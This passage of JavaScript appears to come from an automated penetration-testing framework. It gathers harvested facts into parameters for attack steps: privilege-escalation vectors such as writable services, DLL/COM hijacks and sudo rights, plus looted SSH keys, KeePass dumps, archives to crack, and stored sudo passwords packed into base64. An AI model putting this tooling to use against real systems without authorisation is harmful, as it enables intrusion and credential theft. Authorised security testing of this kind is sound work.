      var wpActs = (Array.isArray(opts.activities) && opts.activities.length)
        ? opts.activities
        : ((resolved && resolved.engagement && Array.isArray(resolved.engagement.activities)) ? resolved.engagement.activities
          : ((root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active() && Array.isArray(root.OBOL.store.active().activities)) ? root.OBOL.store.active().activities : []));
      for (var wai = 0; wai < wpActs.length; wai++) {
        var wa = wpActs[wai];
        if (!wa) continue;
        if (tgt && !_actMatchesTarget(wa, tgt)) continue;
        var waCmd = String(wa.command || wa.dispatch || '');
        if (!/\b(?:curl|wget|httpie|httpx|whatweb|lynx)\b/i.test(waCmd)) continue;
        if (wa.outcome && wa.outcome.kind === 'environment-error') continue;
        var waOut = String(wa.stdout || wa.output || '');
        if (/\bcurl:\s*\(\d+\)/.test(waOut)) continue;
        var urlReWp = /https?:\/\/[^/\s'"]+(\/[^\s'"?#]*)/gi, umWp;
        while ((umWp = urlReWp.exec(waCmd)) !== null) {
          var upNorm = String(umWp[1] || '').trim().toLowerCase().replace(/\/+$/, '') || '/';
          if (upNorm !== '/') inspectedPaths[upNorm] = 1;
        }
      }
      var pickedWebPath = '';
      for (var rwi = 0; rwi < candWebPaths.length; rwi++) {
        var rCand = candWebPaths[rwi];
        var rNorm = rCand.toLowerCase().replace(/\/+$/, '') || '/';
        if (!inspectedPaths[rNorm]) { pickedWebPath = rCand; break; }
      }
      ctx.web_path = pickedWebPath || candWebPaths[0] || '/';
    }
    if (!ctx.service || !ctx.service_binary || !ctx.perm_mode) {
      var svcFacts = fvals('privesc.writable_service_binary').concat(fvals('privesc.modifiable_service_dacl')).concat(fvals('privesc.modifiable_service_registry')).concat(fvals('privesc.weak_service_permission')).concat(fvals('privesc.unquoted_service_path')).concat(fvals('privesc.unquoted_service')).concat(fvals('privesc.sudo_rights'));
      for (var svi = 0; svi < svcFacts.length; svi++) {
        var sv = svcFacts[svi] || {};
        var svName = sv.service || sv.name || sv.unit || (Array.isArray(sv.services) && sv.services[0]) || (Array.isArray(sv.entries) && sv.entries[0]);
        var svBin = sv.binary_path || sv.service_binary || sv.binary || sv.binaryPath || sv.custom_bin || sv.path || (Array.isArray(sv.paths) && sv.paths[0]) || '';
        if (svName && typeof svName === 'object') {
          if (!svBin) svBin = svName.binary_path || svName.service_binary || svName.binary || svName.path || '';
          svName = svName.service || svName.name || svName.unit || svName.path || '';
        }
        if (svName && /^([A-Za-z][A-Za-z0-9_.-]{1,64})\s+(?:Running|Stopped|Paused)\s+(?:Auto|Manual|Disabled)\s+(?:(?!["']?[A-Za-z]:\\).+?\s+)?(["']?[A-Za-z]:\\[^"\r\n]+?\.exe)/i.test(String(svName))) {
          var rawRowM = /^([A-Za-z][A-Za-z0-9_.-]{1,64})\s+(?:Running|Stopped|Paused)\s+(?:Auto|Manual|Disabled)\s+(?:(?!["']?[A-Za-z]:\\).+?\s+)?(["']?[A-Za-z]:\\[^"\r\n]+?\.exe)/i.exec(String(svName));
          if (rawRowM) {
            svName = rawRowM[1].trim();
            if (!svBin || svBin.indexOf('Running') >= 0 || svBin.indexOf('Auto') >= 0) svBin = rawRowM[2].replace(/^["']|["']$/g, '').trim();
          }
        }
        if (svBin && /^([A-Za-z][A-Za-z0-9_.-]{1,64})\s+(?:Running|Stopped|Paused)\s+(?:Auto|Manual|Disabled)\s+(?:(?!["']?[A-Za-z]:\\).+?\s+)?(["']?[A-Za-z]:\\[^"\r\n]+?\.exe)/i.test(String(svBin))) {
          var rawBinRowM = /^([A-Za-z][A-Za-z0-9_.-]{1,64})\s+(?:Running|Stopped|Paused)\s+(?:Auto|Manual|Disabled)\s+(?:(?!["']?[A-Za-z]:\\).+?\s+)?(["']?[A-Za-z]:\\[^"\r\n]+?\.exe)/i.exec(String(svBin));
          if (rawBinRowM) {
            if (!svName) svName = rawBinRowM[1].trim();
            svBin = rawBinRowM[2].replace(/^["']|["']$/g, '').trim();
          }
        }
        if (svName && /[\\/]/.test(String(svName)) && /\.exe\b/i.test(String(svName))) {
          if (!svBin) svBin = String(svName).trim();
          svName = '';
        }
        if (!ctx.service && svName) ctx.service = String(svName).trim();
        if (!ctx.service_binary && svBin && /\.(?:exe|bat|cmd|ps1|vbs)$/i.test(String(svBin))) ctx.service_binary = String(svBin).trim();
        if (!ctx.perm_mode) {
          if (sv.perm_mode) ctx.perm_mode = String(sv.perm_mode).trim();
          else if (sv.binary_writable && !sv.dacl_writable) ctx.perm_mode = 'binary_write';
          else if (sv.dacl_writable && !sv.binary_writable) ctx.perm_mode = 'service_dacl';
          else if (sv.binary_writable) ctx.perm_mode = 'binary_write';
        }
        if (ctx.service && ctx.service_binary && ctx.perm_mode) break;
      }
      if (!ctx.perm_mode) {
        if (fvals('privesc.writable_service_binary').length) ctx.perm_mode = 'binary_write';
        else if (fvals('privesc.modifiable_service_dacl').length) ctx.perm_mode = 'service_dacl';
        else if (fvals('privesc.modifiable_service_registry').length) ctx.perm_mode = 'service_registry';
      }
      if (!ctx.registry_key) {
        var modRegFacts = fvals('privesc.modifiable_service_registry');
        for (var mri = 0; mri < modRegFacts.length; mri++) {
          var mrv = modRegFacts[mri] || {};
          if (mrv.registry_key) { ctx.registry_key = String(mrv.registry_key).trim(); break; }
          if (mrv.service) { ctx.registry_key = 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\' + String(mrv.service).trim(); break; }
        }
        if (!ctx.registry_key && ctx.service) {
          ctx.registry_key = 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\' + String(ctx.service).trim();
        }
      }
      if (!ctx.service) {
        var cfgRevs = fvals('config.review');
        var wantBinLc = String(ctx.service_binary || '').toLowerCase();
        var wantBaseLc = wantBinLc ? wantBinLc.split(/[\\/]/).pop() : '';
        for (var cri = 0; cri < cfgRevs.length && !ctx.service; cri++) {
          var crv = cfgRevs[cri] || {};
          var crList = Array.isArray(crv.services) ? crv.services : (crv.service ? [crv] : []);
          for (var csj = 0; csj < crList.length; csj++) {
            var cse = crList[csj] || {};
            if (!cse.service) continue;
            var cseBin = String(cse.binary_path || '').toLowerCase();
            if (!wantBinLc || (cseBin && (cseBin === wantBinLc || (wantBaseLc && cseBin.split(/[\\/]/).pop() === wantBaseLc)))) {
              ctx.service = String(cse.service).trim();
              if (!ctx.service_binary && cse.binary_path) ctx.service_binary = String(cse.binary_path).trim();
              break;
            }
          }
        }
      }
    }
    if (!ctx.doas_user || !ctx.doas_cmd) {
      var doasFacts = fvals('privesc.doas');
      for (var dai = 0; dai < doasFacts.length; dai++) {
        var dav = doasFacts[dai] || {};
        if (!ctx.doas_user) ctx.doas_user = String(dav.target_user || 'root').trim();
        if (!ctx.doas_cmd && dav.cmd) ctx.doas_cmd = String(dav.cmd).trim();
        if (ctx.doas_user && ctx.doas_cmd) break;
      }
    }
    if (!ctx.sudo_third_party_path || !ctx.sudo_third_party_bin) {
      var tpSudoFacts = fvals('privesc.sudo_third_party');
      for (var tpi = 0; tpi < tpSudoFacts.length; tpi++) {
        var tpv = tpSudoFacts[tpi] || {};
        if (!ctx.sudo_third_party_path && tpv.path) ctx.sudo_third_party_path = String(tpv.path).trim();
        if (!ctx.sudo_third_party_bin && (tpv.bin || tpv.tool)) ctx.sudo_third_party_bin = String(tpv.bin || tpv.tool).trim();
        if (ctx.sudo_third_party_path && ctx.sudo_third_party_bin) break;
      }
    }
    if (!ctx.binary) {
      var sudoBins = fvals('privesc.sudo_binary');
      for (var sbi = 0; sbi < sudoBins.length; sbi++) {
        var sbv = sudoBins[sbi] || {};
        var bName = sbv.binary || sbv.bin || (Array.isArray(sbv.binaries) && sbv.binaries[0]);
        if (bName) { ctx.binary = String(bName).trim(); break; }
      }
      if (!ctx.binary && ctx.suid_binary) ctx.binary = ctx.suid_binary;
    }
    if (!ctx.kernel) {
      var kernFacts = fvals('host.kernel').concat(fvals('privesc.kernel_candidate'));
      if (kernFacts[0] && (kernFacts[0].kernel || kernFacts[0].version || kernFacts[0].release)) {
        ctx.kernel = String(kernFacts[0].kernel || kernFacts[0].version || kernFacts[0].release).trim();
      }
    }
    if (!ctx.sid) {
      var oraSids = fvals('oracle.sid');
      if (oraSids[0] && (oraSids[0].sid || oraSids[0].name)) ctx.sid = String(oraSids[0].sid || oraSids[0].name);
      else if (ctx.domain_sid) ctx.sid = ctx.domain_sid;
    }
    var _sshSelCtx = _selectSshKeyContext(fvals, ctx, opts, tgt, cacheEng, isExplicitAnon);
    if (_sshSelCtx.needsLegacy) ctx._sshNeedsLegacy = true;
    if (!ctx.keyfile && !ctx.key_file) {
      if (_sshSelCtx.keyPath) {
        ctx.keyfile = _sshSelCtx.keyPath;
        ctx.key_file = _sshSelCtx.keyPath;
      }
      if (_sshSelCtx.user) {
        if (!ctx.ssh_user) ctx.ssh_user = _sshSelCtx.user;
        if (!ctx.user || (opts && opts.action && (opts.action.id === 'ssh-key-login' || opts.action.id === 'ssh-key-troubleshoot'))) {
          ctx.user = _sshSelCtx.user;
          ctx.username = _sshSelCtx.user;
        }
      }
    } else {
      if (ctx.keyfile && !ctx.key_file) ctx.key_file = ctx.keyfile;
      else if (ctx.key_file && !ctx.keyfile) ctx.keyfile = ctx.key_file;
      if (_sshSelCtx.isProven && _sshSelCtx.keyPath && !((opts && opts.params && (opts.params.keyfile || opts.params.key_file)))) {
        ctx.keyfile = _sshSelCtx.keyPath;
        ctx.key_file = _sshSelCtx.keyPath;
      }
    }
    if (!ctx.key_file || !ctx.encrypted_file) {
      var gpgPool = fvals('loot.material').concat(fvals('config.review')).concat(fvals('privesc.backup_files')).concat(fvals('loot.files'));
      for (var gpi = 0; gpi < gpgPool.length; gpi++) {
        var gpv = gpgPool[gpi] || {};
        var gpFiles = Array.isArray(gpv.files) ? gpv.files.map(function (f) { return (f && typeof f === 'object') ? (f.path || f.file || f.name || '') : String(f || ''); }) : [];
        if (gpv.path || gpv.file) gpFiles.unshift(String(gpv.path || gpv.file));
        if (gpv.key_file && !ctx.key_file) ctx.key_file = String(gpv.key_file);
        if (gpv.encrypted_file && !ctx.encrypted_file) ctx.encrypted_file = String(gpv.encrypted_file);
        for (var gpfi = 0; gpfi < gpFiles.length; gpfi++) {
          var gpf = String(gpFiles[gpfi] || '').trim();
          if (!gpf) continue;
          if (!ctx.key_file && /(?:private|secret|secring|id_gpg|\.(?:key|asc|sec|prv)$)/i.test(gpf) && !/\.(?:gpg|enc)$/i.test(gpf)) {
            ctx.key_file = gpf;
          } else if (!ctx.encrypted_file && /\.(?:gpg|pgp|enc|asc)$/i.test(gpf) && gpf !== ctx.key_file) {
            ctx.encrypted_file = gpf;
          }
        }
        if (!ctx.key_file && gpFiles.length) {
          var anyAscKey = gpFiles.find(function (f) { return /\.(?:asc|key|pgp|gpg)$/i.test(String(f || '')); });
          if (anyAscKey) ctx.key_file = String(anyAscKey).trim();
        }
      }
      if (ctx.key_file && !ctx.keyfile) ctx.keyfile = ctx.key_file;
    }
    if (!ctx.jdwp_port) {
      var jdwpFacts = fvals('vuln.jdwp');
      for (var jdi = 0; jdi < jdwpFacts.length; jdi++) {
        var jdv = jdwpFacts[jdi] || {};
        var jdp = jdv.port || jdv.jdwp_port;
        if (jdp && /^\d{2,5}$/.test(String(jdp))) { ctx.jdwp_port = String(jdp); break; }
      }
      if (!ctx.jdwp_port && allListenPorts.length) {
        var jLp = allListenPorts.find(function (p) { return /^(?:8000|5005|8787)$/.test(p); });
        if (jLp) ctx.jdwp_port = jLp;
      }
      if (!ctx.jdwp_port && (jdwpFacts.length > 0 || (opts.action && (opts.action.id === 'jdwp-debug' || opts.action.id === 'jdwp-local-privesc')))) {
        var jOpen = ['8000', '8787', '5005'].find(function (jp) {
          return (facts && typeof facts.has === 'function' && facts.has('port:' + jp)) || ports.indexOf(Number(jp)) >= 0;
        });
        if (jOpen) ctx.jdwp_port = jOpen;
      }
    }
    if (!ctx.cert_file && ctx.pfx) {
      ctx.cert_file = ctx.pfx;
    }
    if (!ctx.spn_host) {
      var spnNorm = function (raw) {
        var s = String(raw || '').trim();
        var cnM = /^CN=([^,]+),/i.exec(s);
        if (cnM) s = cnM[1].trim();
        if (!s || /^the domain object$/i.test(s)) return '';
        return s.split('@')[0].trim();
      };
      var delFacts = fvals('ad.delegation').concat(fvals('ad.rbcd')).concat(fvals('ad.unconstrained'));
      for (var dli = 0; dli < delFacts.length; dli++) {
        var dlv = delFacts[dli] || {};
        var spnTgt = spnNorm(dlv.target || dlv.spn_host || (dlv.spn ? String(dlv.spn).split('/')[1] : ''));
        if (spnTgt) { ctx.spn_host = spnTgt; break; }
      }
      if (!ctx.spn_host) {
        var spnAclList = fvals('ad.acl_lead');
        for (var sai = 0; sai < spnAclList.length && !ctx.spn_host; sai++) {
          var sav = spnAclList[sai] || {};
          var sac = []
            .concat(Array.isArray(sav.rbcd_targets) ? sav.rbcd_targets : [])
            .concat(Array.isArray(sav.computer_targets) ? sav.computer_targets : []);
          for (var sak = 0; sak < sac.length; sak++) {
            var spnC = spnNorm(sac[sak]);
            if (spnC) {
              ctx.spn_host = spnC.indexOf('.') < 0 && !/\$$/.test(spnC) ? (spnC + '$') : spnC;
              break;
            }
          }
        }
      }
      if (!ctx.spn_host && (ctx.dc_account || ctx.dc_fqdn || ctx.hostname || ctx.target)) {
        ctx.spn_host = ctx.dc_account || ctx.dc_fqdn || ctx.hostname || ctx.target;
      }
    }
    if (!ctx.export) {
      var nfsEx = fvals('nfs.exports').concat(fvals('privesc.nfs_no_root_squash'));
      for (var nfi = 0; nfi < nfsEx.length; nfi++) {
        var nfv = nfsEx[nfi] || {};
        if (nfv.path || nfv.export || (Array.isArray(nfv.exports) && nfv.exports[0])) {
          ctx.export = String(nfv.path || nfv.export || nfv.exports[0]);
          break;
        }
      }
    }
    if (!ctx.community) {
      var snmpCom = fvals('snmp.community');
      if (snmpCom[0] && (snmpCom[0].community || snmpCom[0].value)) ctx.community = String(snmpCom[0].community || snmpCom[0].value);
    }
    if (!ctx.module) {
      var modFacts = fvals('rsync.modules').concat(fvals('privesc.script_sink')).concat(fvals('privesc.python_hijack'));
      for (var mdi = 0; mdi < modFacts.length; mdi++) {
        var mdv = modFacts[mdi] || {};
        if (mdv.module || mdv.name || (Array.isArray(mdv.modules) && mdv.modules[0])) {
          ctx.module = String(mdv.module || mdv.name || mdv.modules[0]);
          break;
        }
      }
    }
    if (!ctx.kdbx_file || !ctx.dump_file) {
      var kdbxFacts = fvals('loot.keepass_dump').concat(fvals('loot.material')).concat(fvals('privesc.backup_files')).concat(fvals('loot.files'));
      for (var kbi = 0; kbi < kdbxFacts.length; kbi++) {
        var kbv = kdbxFacts[kbi] || {};
        var kbFiles = Array.isArray(kbv.files) ? kbv.files.map(function (f) { return (f && typeof f === 'object') ? (f.path || f.file || f.name || '') : String(f || ''); }) : [];
        var kbPath = kbv.kdbx_file || ((kbv.path || kbv.file) && /\.kdbx$/i.test(String(kbv.path || kbv.file)) ? (kbv.path || kbv.file) : '') || kbFiles.find(function (f) { return /\.kdbx$/i.test(String(f)) && /[\\/]/.test(String(f)); }) || kbFiles.find(function (f) { return /\.kdbx$/i.test(String(f)); }) || '';
        if (kbPath && /\.kdbx$/i.test(String(kbPath)) && (!ctx.kdbx_file || (!/[\\/]/.test(ctx.kdbx_file) && /[\\/]/.test(String(kbPath))))) ctx.kdbx_file = String(kbPath);
        var dmpPath = kbv.dump_file || ((kbv.path || kbv.file) && /\.(?:dmp|dump|core|mem)$/i.test(String(kbv.path || kbv.file)) ? (kbv.path || kbv.file) : '') || kbFiles.find(function (f) { return /\.(?:dmp|dump|core|mem)$/i.test(String(f)) && /[\\/]/.test(String(f)); }) || kbFiles.find(function (f) { return /\.(?:dmp|dump|core|mem)$/i.test(String(f)); }) || '';
        if (dmpPath && (!ctx.dump_file || (!/[\\/]/.test(ctx.dump_file) && /[\\/]/.test(String(dmpPath))))) ctx.dump_file = String(dmpPath);
      }
    }
    if (!ctx.kdbx_file_base && ctx.kdbx_file) {
      ctx.kdbx_file_base = String(ctx.kdbx_file).replace(/^.*[\\/]/, '');
    }
    if (!ctx.image) {
      var dockerImgFacts = fvals('docker.images').concat(fvals('privesc.docker_group'));
      for (var dimi = dockerImgFacts.length - 1; dimi >= 0; dimi--) {
        var dimv = dockerImgFacts[dimi] || {};
        var dimPick = dimv.image || (Array.isArray(dimv.images) && dimv.images[0]) || '';
        if (dimPick && !/^<none>(?::|$)/i.test(String(dimPick).trim())) {
          ctx.image = String(dimPick).trim();
          break;
        }
      }
    }
    if (!ctx.archive) {
      var archFacts = fvals('loot.material').concat(fvals('privesc.backup_files')).concat(fvals('loot.files'));
      var rawArchCands = [];
      for (var ari = 0; ari < archFacts.length; ari++) {
        var arv = archFacts[ari] || {};
        if (Array.isArray(arv.files)) {
          arv.files.forEach(function (f) {
            var fp = (f && typeof f === 'object') ? (f.path || f.file || f.name || '') : String(f || '');
            if (fp && /\.(?:zip|7z|rar)$/i.test(fp) && rawArchCands.indexOf(fp) === -1) rawArchCands.push(fp);
          });
        }
        var singleAr = arv.archive || arv.path || arv.file || '';
        if (singleAr && /\.(?:zip|7z|rar)$/i.test(String(singleAr)) && rawArchCands.indexOf(String(singleAr)) === -1) {
          rawArchCands.push(String(singleAr));
        }
      }
      var qualBaseMap = Object.create(null);
      rawArchCands.forEach(function (fp) {
        var s = String(fp || '');
        if (/[\\/]/.test(s) && !/^\.[\\/]/.test(s)) {
          qualBaseMap[s.replace(/^.*[\\/]/, '').toLowerCase()] = true;
        }
      });
      var allArchCands = rawArchCands.filter(function (fp) {
        var s = String(fp || '');
        if (/[\\/]/.test(s) && !/^\.[\\/]/.test(s)) return true;
        return !qualBaseMap[s.replace(/^.*[\\/]/, '').toLowerCase()];
      });
      if (allArchCands.length) {
        allArchCands.sort(function (a, b) {
          var qa = (/[\\/]/.test(String(a)) && !/^\.[\\/]/.test(String(a))) ? 1 : 0;
          var qb = (/[\\/]/.test(String(b)) && !/^\.[\\/]/.test(String(b))) ? 1 : 0;
          if (qa !== qb) return qa - qb;
          var ba = String(a).replace(/^.*[\\/]/, '');
          var bb = String(b).replace(/^.*[\\/]/, '');
          return ba.localeCompare(bb, undefined, { numeric: true, sensitivity: 'base' }) || String(a).localeCompare(String(b), undefined, { numeric: true, sensitivity: 'base' });
        });
        var triedArchMap = Object.create(null);
        var engActsForArch = Array.isArray(opts.activities) ? opts.activities : ((cacheEng && Array.isArray(cacheEng.activities)) ? cacheEng.activities : []);
        for (var aai = 0; aai < engActsForArch.length; aai++) {
          var aAct = engActsForArch[aai];
          if (!aAct) continue;
          var aActTgt = aAct.target || (/^host:/.test(aAct.scope || '') ? aAct.scope.slice(5) : '');
          if (tgt && aActTgt && aActTgt !== tgt) continue;
          var aOut = String(aAct.output || aAct.stdout || '');
          var aCmd = String(aAct.command || aAct.dispatch || '');
          var aBlob = aCmd + '\n' + aOut;
          if (!/zip2john|7z2john|rar2john|fcrackzip|\bunzip\b|\b7z\s+x\b|\bunrar\b/i.test(aBlob)) continue;
          if (!aOut.trim() && !(aAct.outcome && aAct.outcome.retireCommand)) continue;
          for (var aci = 0; aci < allArchCands.length; aci++) {
            var candFull = allArchCands[aci];
            var candBase = candFull.replace(/^.*[\\/]/, '');
            if (aBlob.indexOf(candFull) !== -1 || (candBase && aBlob.indexOf(candBase) !== -1)) {
              triedArchMap[candFull] = true;
            }
          }
        }
        var untriedArchs = allArchCands.filter(function (c) { return !triedArchMap[c]; });
        var pickPool = untriedArchs.length ? untriedArchs : allArchCands;
        ctx.archive = pickPool[pickPool.length - 1];
      }
    }
    if (!ctx.archive_dir && ctx.archive) {
      var archRef = String(ctx.archive);
      var archSlash = archRef.lastIndexOf('/');
      ctx.archive_dir = archSlash > 0 ? archRef.slice(0, archSlash) : (archSlash === 0 ? '/' : '.');
    }
    if (OBOL.pack && OBOL.pack.computeLinuxSwitchCandidates) {
      var swInfoCtx = OBOL.pack.computeLinuxSwitchCandidates(facts);
      var swUsersArr = (swInfoCtx && swInfoCtx.users && swInfoCtx.users.length) ? swInfoCtx.users : (ctx.user ? [String(ctx.user)] : []);
      var swPwsArr = (swInfoCtx && swInfoCtx.passwords && swInfoCtx.passwords.length) ? swInfoCtx.passwords : (ctx.password ? [String(ctx.password)] : []);
      if (swUsersArr.length && swPwsArr.length) {
        if (!ctx.switch_user) ctx.switch_user = swUsersArr[0];
        if (!ctx.switch_users) ctx.switch_users = swUsersArr.join(', ');
        if (!ctx.switch_password) ctx.switch_password = swPwsArr[0];
        if (!ctx.switch_candidates_b64) ctx.switch_candidates_b64 = toBase64Utf8(JSON.stringify({ users: swUsersArr, passwords: swPwsArr }));
      }
    }
    if (!ctx.sudo_user || !ctx.sudo_password || !ctx.sudo_auth_b64) {
      var srFacts = fvals('privesc.sudo_rights');
      var hasSudoEvidence = srFacts.length > 0 || fvals('privesc.sudo').length > 0 || fvals('privesc.sudo_binary').length > 0;
      var srLast = srFacts.length ? (srFacts[srFacts.length - 1] || {}) : {};
      var sudoU = String(srLast.user || srLast.principal || (hasSudoEvidence ? (ctx.user || '') : '')).trim();
      var sudoP = String(srLast.password || '').trim();
      if (sudoU && !sudoP) {
        var rawScopedForSudo = (facts && facts._resolvedContext && Array.isArray(facts._resolvedContext.allScopedFacts))
          ? facts._resolvedContext.allScopedFacts
          : ((facts && Array.isArray(facts.facts)) ? facts.facts : []);
        var sudoTgtScope = ctx.target ? ('host:' + ctx.target) : '';
        var validatedSudoP = '', fallbackSudoP = '';
        for (var sri = rawScopedForSudo.length - 1; sri >= 0; sri--) {
          var srf = rawScopedForSudo[sri];
          if (!srf || (srf.state && srf.state !== 'supported') || !srf.value || !srf.value.password) continue;
          if (sudoTgtScope && srf.scope && srf.scope.indexOf('host:') === 0 && srf.scope !== 'host:target' && srf.scope !== sudoTgtScope) continue;
          var srfU = String(srf.value.user || srf.value.username || '').replace(/^.*[\\/]/, '').split('@')[0].trim();
          if (srfU && srfU.toLowerCase() === sudoU.toLowerCase()) {
            var candP = String(srf.value.password).trim();
            if (!candP) continue;
            if (srf.kind === 'credential.validated') {
              validatedSudoP = candP;
              break;
            }
            if (!fallbackSudoP) fallbackSudoP = candP;
          }
        }
        sudoP = validatedSudoP || fallbackSudoP;
        if (!sudoP && ctx.password && (!ctx.user || String(ctx.user).toLowerCase() === sudoU.toLowerCase())) {
          sudoP = String(ctx.password);
        }
      }
      if (sudoU || srFacts.length > 0) {
        if (!ctx.sudo_user && sudoU) ctx.sudo_user = sudoU;
        if (!ctx.sudo_password && sudoP) ctx.sudo_password = sudoP;
        if (!ctx.sudo_auth_b64) ctx.sudo_auth_b64 = toBase64Utf8(JSON.stringify({ user: sudoU, password: sudoP, nopasswd: !!srLast.nopasswd }));
      }
    }
    if (!ctx.task_name || !ctx.task_target) {
      var schFacts = fvals('privesc.scheduled_task').concat(fvals('privesc.script_sink'));
      for (var sti = 0; sti < schFacts.length; sti++) {
        var stRaw = schFacts[sti] || {};
        var stList = (Array.isArray(stRaw.tasks) && stRaw.tasks.length) ? stRaw.tasks.concat([stRaw]) : [stRaw];
        for (var stj = 0; stj < stList.length; stj++) {
          var stv = stList[stj] || {};
          var candTaskName = String(stv.task_name || stv.taskName || stv.name || stv.task || '').trim();
          if (candTaskName && (!ctx.task_name || (candTaskName.charAt(0) === '\\' && ctx.task_name.charAt(0) !== '\\'))) ctx.task_name = candTaskName;
          if (!ctx.task_target && (stv.task_target || stv.taskTarget || stv.target || stv.path || stv.binary || stv.script || stv.command)) ctx.task_target = String(stv.task_target || stv.taskTarget || stv.target || stv.path || stv.binary || stv.script || stv.command).trim();
        }
      }
    }
    if (!ctx.artifact_file || !ctx.artifact_url) {
      var baFacts = fvals('loot.binary_artifact').concat(fvals('loot.file'));
      for (var bai = 0; bai < baFacts.length; bai++) {
        var bav = baFacts[bai] || {};
        var baFile = bav.artifact_file || bav.file || (bav.path ? String(bav.path).replace(/^.*[\\/]/, '') : '');
        var baUrl = bav.artifact_url || bav.url || '';
        if (!baUrl && baFile && ctx.target) {
          var baProto = String(bav.protocol || bav.via || '').toLowerCase();
          var baPath = String(bav.path || baFile).replace(/^\/+/, '');
          if (baProto.indexOf('ftp') === 0) baUrl = 'ftp://' + ctx.target + (ctx.ftp_port && String(ctx.ftp_port) !== '21' ? ':' + ctx.ftp_port : '') + '/' + baPath;
          else if (baProto.indexOf('http') === 0 || ctx.web_origin) baUrl = (ctx.web_origin || ('http://' + ctx.target)) + '/' + baPath;
          else baUrl = 'ftp://' + ctx.target + '/' + baPath;
        }
        if (!ctx.artifact_file && baFile) ctx.artifact_file = String(baFile).trim();
        if (!ctx.artifact_url && baUrl) ctx.artifact_url = String(baUrl).trim();
        if (ctx.artifact_file && ctx.artifact_url) break;
      }
    }
    if (!ctx.installer_url) {
      var instFacts = fvals('web.installer_exposed');
      for (var ini = 0; ini < instFacts.length; ini++) {
        var inv = instFacts[ini] || {};
        var inUrl = inv.installer_url || inv.url || '';
        if (!inUrl && inv.path) {
          var baseOrig = inv.origin || ctx.web_origin || (ctx.target ? ('http://' + ctx.target + (ctx.web_port && String(ctx.web_port) !== '80' ? ':' + ctx.web_port : '')) : '');
          if (baseOrig) inUrl = baseOrig.replace(/\/+$/, '') + '/' + String(inv.path).replace(/^\/+/, '');
        }
        if (inUrl) { ctx.installer_url = String(inUrl).trim(); break; }
      }
    }
    if (!ctx.arsenal_www) {
      ctx.arsenal_www = (opts && opts.arsenal && opts.arsenal.wwwdir) ? String(opts.arsenal.wwwdir) : '/home/kali/.obol/arsenal/www';
    }
    if (!ctx.dll_name || !ctx.dll_path) {
      var dllFacts = fvals('privesc.dll_hijack').concat(fvals('privesc.dll_hijack_candidate'));
      for (var dhi = 0; dhi < dllFacts.length; dhi++) {
        var dhv = dllFacts[dhi] || {};
        if (!ctx.dll_name && (dhv.dll_name || dhv.dllName || dhv.dll || dhv.name)) ctx.dll_name = String(dhv.dll_name || dhv.dllName || dhv.dll || dhv.name).trim().replace(/\.dll$/i, '');
        if (!ctx.dll_path && (dhv.dll_path || dhv.dllPath || dhv.dir || dhv.path)) ctx.dll_path = String(dhv.dll_path || dhv.dllPath || dhv.dir || dhv.path).trim();
      }
    }
    if (!ctx.unquoted_binary && ctx.service_binary && /\s/.test(ctx.service_binary)) {
      var uqClean = String(ctx.service_binary).replace(/^["']+|["']+$/g, '').split(/\s+\/|(?:\.exe)\b/i)[0];
      var uqLastSlash = uqClean.lastIndexOf('\\');
      if (uqLastSlash > 2) {
        var uqDir = uqClean.slice(0, uqLastSlash);
        var uqSegs = uqDir.split('\\');
        for (var uqi = uqSegs.length - 1; uqi >= 1; uqi--) {
          if (uqSegs[uqi].indexOf(' ') > 0) {
            ctx.unquoted_binary = uqSegs.slice(0, uqi).join('\\') + '\\' + uqSegs[uqi].split(' ')[0] + '.exe';
            break;
          }
        }
      }
    }
    if (!ctx.clsid) {
      var comFacts = fvals('privesc.com_hijack');
      if (comFacts[0] && (comFacts[0].clsid || comFacts[0].id)) ctx.clsid = String(comFacts[0].clsid || comFacts[0].id).trim();
    }
    if (!ctx.pipe_name) {
      var pipeFacts = fvals('privesc.named_pipe');
      if (pipeFacts[0] && (pipeFacts[0].pipe_name || pipeFacts[0].pipe || pipeFacts[0].name)) ctx.pipe_name = String(pipeFacts[0].pipe_name || pipeFacts[0].pipe || pipeFacts[0].name).trim().replace(/^\\\\\.\\pipe\\/i, '');
    }
    if (!ctx.unit || !ctx.unit_path) {
      var unitFacts = fvals('privesc.systemd_timer').concat(fvals('privesc.writable_systemd_unit')).concat(fvals('privesc.writable_service')).concat(fvals('privesc.weak_service_permission'));
      for (var uni = 0; uni < unitFacts.length; uni++) {
        var unv = unitFacts[uni] || {};
        if (!ctx.unit && (unv.unit || unv.service || unv.name)) ctx.unit = String(unv.unit || unv.service || unv.name).trim();
        if (!ctx.unit_path && (unv.unit_path || unv.unitPath || unv.path)) ctx.unit_path = String(unv.unit_path || unv.unitPath || unv.path).trim();
      }
    }
    if (!ctx.writable_dir) {
      var wdFacts = fvals('privesc.wildcard_injection').concat(fvals('privesc.writable_dir')).concat(fvals('privesc.script_sink')).concat(fvals('privesc.cron_writable')).concat(fvals('privesc.cron_wildcard'));
      for (var wdi = 0; wdi < wdFacts.length; wdi++) {
        var wdv = wdFacts[wdi] || {};
        if (wdv.writable_dir || wdv.writableDir || wdv.dir || wdv.directory || wdv.path) {
          ctx.writable_dir = String(wdv.writable_dir || wdv.writableDir || wdv.dir || wdv.directory || wdv.path).trim();
          break;
        }
      }
    }
    if (!ctx.script_path || !ctx.script_dir) {
      var pyFacts = fvals('privesc.python_hijack').concat(fvals('privesc.script_sink')).concat(fvals('privesc.cron_writable')).concat(fvals('privesc.writable_script')).concat(fvals('privesc.suspicious_script')).concat(fvals('privesc.root_scheduled_script'));
      for (var pyi = 0; pyi < pyFacts.length; pyi++) {
        var pyv = pyFacts[pyi] || {};
        var spCand = pyv.script_path || pyv.scriptPath || pyv.script || pyv.path || pyv.file || '';
        var sdCand = pyv.script_dir || pyv.scriptDir || pyv.dir || pyv.directory || '';
        if (!ctx.script_path && spCand) ctx.script_path = String(spCand).trim();
        if (!ctx.script_dir && sdCand) ctx.script_dir = String(sdCand).trim();
        if (!ctx.script_dir && ctx.script_path) {
          if (ctx.script_path.indexOf('/') >= 0) ctx.script_dir = ctx.script_path.slice(0, ctx.script_path.lastIndexOf('/')) || '/';
          else if (ctx.script_path.indexOf('\\') >= 0) ctx.script_dir = ctx.script_path.slice(0, ctx.script_path.lastIndexOf('\\')) || '';
        }
      }
    }
    if (!ctx.script_name && ctx.script_path) {
      ctx.script_name = String(ctx.script_path).replace(/^.*[\\/]/, '');
    }
    if (!ctx.socket_path) {
